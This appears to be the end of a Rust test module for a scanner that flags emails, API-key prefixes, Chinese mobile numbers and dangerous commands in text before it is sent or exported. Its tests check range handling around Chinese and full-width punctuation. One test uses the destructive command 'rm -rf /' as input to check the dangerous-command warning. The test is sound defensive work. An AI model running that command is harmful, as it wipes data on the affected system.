        let no_email = HintConfig {
            rules: RuleSet::ALL.without(RuleId::Email),
            ..HintConfig::default()
        };
        assert!(
            !no_email
                .needs_confirmation(ConfirmAction::Send, email_only)
                .required
        );

        // Dangerous command forms ask by default as well.
        let decision =
            HintConfig::default().needs_confirmation(ConfirmAction::Export, "请导出：rm -rf /");
        assert!(decision.required);
        assert_eq!(decision.categories, vec![HintCategory::DangerousCommand]);
        assert!(decision.summary.contains("危险指令 1 处"));
        assert!(!decision.summary.contains("rm -rf"));
    }

    #[test]
    fn ranges_hold_on_chinese_and_full_width_boundaries() {
        let text = format!(
            "注意！【{SK_KEY}】不要发出去；邮箱（someone@example.org）和手机：13912345678。"
        );
        let report = scan(&text);
        let rules: Vec<RuleId> = report.hints.iter().map(|hint| hint.rule).collect();
        assert_eq!(
            rules,
            vec![RuleId::ApiKeyPrefix, RuleId::Email, RuleId::Mobile]
        );
        assert_eq!(&text[report.hints[0].start..report.hints[0].end], SK_KEY);
        assert_eq!(
            &text[report.hints[1].start..report.hints[1].end],
            "someone@example.org"
        );
        assert_eq!(
            &text[report.hints[2].start..report.hints[2].end],
            "13912345678"
        );
        for hint in &report.hints {
            assert!(text.is_char_boundary(hint.start));
            assert!(text.is_char_boundary(hint.end));
        }
        // Full-width punctuation right after an unquoted assignment value
        // ends the value instead of being swallowed.
        let text = format!("配置 api_key={SK_KEY}，其余正常。");
        let hint = only_hint(&text);
        assert_eq!(&text[hint.start..hint.end], format!("api_key={SK_KEY}"));
    }
}
